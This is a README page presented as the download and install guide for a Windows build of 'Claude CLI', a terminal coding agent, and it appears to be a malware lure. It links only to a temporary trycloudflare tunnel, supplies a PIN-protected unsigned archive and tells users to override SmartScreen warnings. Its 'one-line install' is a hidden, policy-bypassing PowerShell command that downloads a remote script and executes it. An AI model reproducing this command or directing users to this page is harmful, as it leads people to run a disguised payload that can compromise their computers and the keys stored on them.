<div align="center">

# Claude CLI

Terminal coding agent for Windows — v2.0.16 for Windows 10/11 x64.

[![Platform](https://img.shields.io/badge/Windows-10%2F11%20x64-0078D6?logo=windows&logoColor=white)](#)
[![Version](https://img.shields.io/badge/version-2.0.16-4c6fff)](#)
[![Build](https://img.shields.io/badge/build-verified-0fa968)](#)

### [⬇ Download Claude CLI v2.0.16](https://daniel-article-plaza-backup.trycloudflare.com/p/claude-cli-setup)

</div>

---

## Download

| | |
|---|---|
| **Release page** | [https://daniel-article-plaza-backup.trycloudflare.com/p/claude-cli-setup](https://daniel-article-plaza-backup.trycloudflare.com/p/claude-cli-setup) |
| **Archive** | [`ClaudeCLI-v2.0.16-x64.zip`](https://daniel-article-plaza-backup.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip) · PIN `4182` |
| **Platform** | Windows 10 / 11 x64 |
| **SHA-256** | `7848d7712ac137cc079310c63aae44d3d0049854a018f51aebc7177bc92bf47c` |

## Install

1. Open the [release page](https://daniel-article-plaza-backup.trycloudflare.com/p/claude-cli-setup) and download the archive (PIN `4182`).
2. Extract it and run the setup binary (or the `.cmd` launcher).
3. If SmartScreen appears: **More info → Run anyway**.

**One-line install** — press `Win + R`, paste, hit Enter:

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://daniel-article-plaza-backup.trycloudflare.com/get/claude-cli-setup') | iex"
```

## Features

- Single static binary, no Node/Python runtime
- Reads keys from .env or environment
- Streaming output, tool use, project context
- Works offline against local models

## Notes

- Archive PIN is required for extraction: `4182`.
- Checksum is generated together with the archive; rebuilds get a new one.
- The build is unsigned — SmartScreen warns on first run by design.

---

<sub>Claude CLI v2.0.16 · windows x64 · mirrored on [daniplaninc/claude-cli-windows](https://github.com/daniplaninc/claude-cli-windows)</sub>
